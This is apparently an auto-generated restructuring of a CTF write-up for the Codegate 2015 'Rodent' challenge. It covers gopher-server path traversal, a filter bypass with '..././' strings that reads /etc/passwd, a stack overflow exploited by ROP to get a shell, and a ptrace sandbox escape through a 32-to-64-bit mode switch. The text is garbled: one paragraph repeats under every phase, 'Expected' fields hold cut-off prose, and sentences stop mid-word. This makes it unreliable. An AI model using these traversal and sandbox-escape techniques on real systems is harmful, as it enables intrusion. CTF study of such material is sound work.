# Rodent - Pwn 800 problem

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1C3D04DA40AD78BB`
> Repository: pwning/public-writeup
> Original path: codegate2015/pwn800-rodent/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2015/pwn800-rodent/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** Codegate 2015
**Difficulty:** 

## Description

Rodent was a multi-part challenge. The first part was a simple gopher server, and the second involved escaping a ptrace sandbox. To start with, all we were given was the IP/port of the gopher server.

## Concept

Rodent was a multi-part challenge. The first part was a simple gopher server, and the second involved escaping a ptrace sandbox. To start with, all we were given was the IP/port of the gopher server.

## Objective

Reproduce the documented solution for Rodent - Pwn 800 problem and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Dumping the binary
- Dumping the binary (command 2)
- Dumping the binary (command 3)
- Getting a shell

## Tools

netcat, file

## Phases

### exfiltration: Dumping the binary

Our first goal was to dump the binary for the gopher server. Connecting and sending .., we see what looks like the gopher binary (as well as a flag file) in the directory listing: However, trying to download the files showed that path traversal seemed blocked (plus file paths containing "flag" were specially filtered): Since ../../../../etc/passwd was seemingly rewritten to /etc/passwd, we decided to check the program was naively replacing ../ with the empty string. This turned out to be exactly

```bash
nc -v {target_ip} 7777
Connection to {target_ip} 7777 port [tcp/*] succeeded!
..
i*****************************          (fake)  1
i*     Welcome to rodent     *          (fake)  1
i*                           *          (fake)  1
i*   Now with experimental   *          (fake)  1
i*         features!         *          (fake)  1
i*****************************          (fake)  1
9rodent /../rodent      rodent.codegate.int     7777
1.      /../.   rodent.codegate.int     7777
9.bash_logout   /../.bash_logout        rodent.codegate.int     7777
1data   /../data        rodent.codegate.int     7777
9.bash_history  /../.bash_history       rodent.codegate.int     7777
9.profile       /../.profile    rodent.codegate.int     7777
9flag   /../flag        rodent.codegate.int     7777
1..     /../..  rodent.codegate.int     7777
9.bashrc        /../.bashrc     rodent.codegate.int     7777
```

**Expected:** we see what looks like the gopher binary (as well as a flag file) in the directory listing: However, trying to download the files showed that path traversal seemed blocked (plus file paths containing "flag" were specially filtered): Since .

### exfiltration: Dumping the binary (command 2)

Our first goal was to dump the binary for the gopher server. Connecting and sending .., we see what looks like the gopher binary (as well as a flag file) in the directory listing: However, trying to download the files showed that path traversal seemed blocked (plus file paths containing "flag" were specially filtered): Since ../../../../etc/passwd was seemingly rewritten to /etc/passwd, we decided to check the program was naively replacing ../ with the empty string. This turned out to be exactly

```bash
nc -v {target_ip} 7777
Connection to {target_ip} 7777 port [tcp/*] succeeded!
../flag
3*** No key for you *** /flag   error.host      1

nc -v {target_ip} 7777
Connection to {target_ip} 7777 port [tcp/*] succeeded!
../../../etc/passwd
3*** Could not resolve path *** /etc/passwd     error.host      1
```

**Expected:** we see what looks like the gopher binary (as well as a flag file) in the directory listing: However, trying to download the files showed that path traversal seemed blocked (plus file paths containing "flag" were specially filtered): Since .

### exfiltration: Dumping the binary (command 3)

Our first goal was to dump the binary for the gopher server. Connecting and sending .., we see what looks like the gopher binary (as well as a flag file) in the directory listing: However, trying to download the files showed that path traversal seemed blocked (plus file paths containing "flag" were specially filtered): Since ../../../../etc/passwd was seemingly rewritten to /etc/passwd, we decided to check the program was naively replacing ../ with the empty string. This turned out to be exactly

```bash
nc -v {target_ip} 7777
Connection to {target_ip} 7777 port [tcp/*] succeeded!
..././..././..././etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

**Expected:** we see what looks like the gopher binary (as well as a flag file) in the directory listing: However, trying to download the files showed that path traversal seemed blocked (plus file paths containing "flag" were specially filtered): Since .

### exploitation: Getting a shell

Reversing the binary, we found a pretty obvious buffer overflow. The gopher server implements a special extension, where if a tab is sent, it reads some additional data into a stack buffer. The code looked something like this: If len is 0, then, then after_line_length is also set to 0, and the program will run: The program has no canary, and we have the libc base, so it is simple to ROP to recv/system and get a shell:

```c
char *tab = strchr(ptr, '\t');
if (tab) {
  char *data = tab + 1;
  int len = atoi(data);
  if ((unsigned int) len > 0x1FF)
    send_err(fd, s, "Too much extra data");
  size_t after_line_length = buf + buf_len - line_end;
  if (len < (signed int) after_line_length)
    after_line_length = len;
  memcpy(stack_buf, src, n);
  recv(fd, &stack_buf[after_line_length], len - after_line_length - 1, 0);
  ...
}
```

### exploitation: Getting a shell (command 2)

Reversing the binary, we found a pretty obvious buffer overflow. The gopher server implements a special extension, where if a tab is sent, it reads some additional data into a stack buffer. The code looked something like this: If len is 0, then, then after_line_length is also set to 0, and the program will run: The program has no canary, and we have the libc base, so it is simple to ROP to recv/system and get a shell:

```c
recv(fd, stack_buf, -1, 0);
```

### exploitation: Getting a shell (command 3)

Reversing the binary, we found a pretty obvious buffer overflow. The gopher server implements a special extension, where if a tab is sent, it reads some additional data into a stack buffer. The code looked something like this: If len is 0, then, then after_line_length is also set to 0, and the program will run: The program has no canary, and we have the libc base, so it is simple to ROP to recv/system and get a shell:

```bash
cat /home/rodent/flag
for the next stage, see /home/sandbucket
```

### analysis: Bugs

There are two main issues with the implementation of the sandbox. First, when the ptrace sandbox checks syscall numbers, it assumes 32 bit syscalls. By doing a far return to a cs of 0x33, we can switch our process to 64 bit mode and use 64 bit syscalls: Since 64 bit syscall numbers are different from 32 bit ones, this allows us to call otherwise blacklisted system calls. Second, the directory which the program chroots into is writable by the user running the sandboxed code (even worse, /home/san

```nasm
push 0x33
  call getpc
getpc:
  add dword [esp], 5
  retf
```

**Expected:** return to a cs of 0x33, we can switch our process to 64 bit mode and use 64 bit syscalls: Since 64 bit syscall numbers are different from 32 bit ones, this allows us to call otherwise blacklisted system calls.

### analysis: Escaping

The 64 bit syscall number for clone is 0x38, which does not match any of the the syscall numbers in the blacklist. We switch to 64-bit mode and call clone(CLONE_UNTRACED, NULL, NULL, NULL) to create a process which is not watched by the ptrace sandbox. From here, the simplest solution would be to write a setuid binary into the chroot directory, then run it as the rodent user to get a shell as sandbucket. However, we didn't think of this and ended up doing something a litle more convoluted instea

**Expected:** gophers_in_the_sandbox

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2015/pwn800-rodent/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2015/pwn800-rodent/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
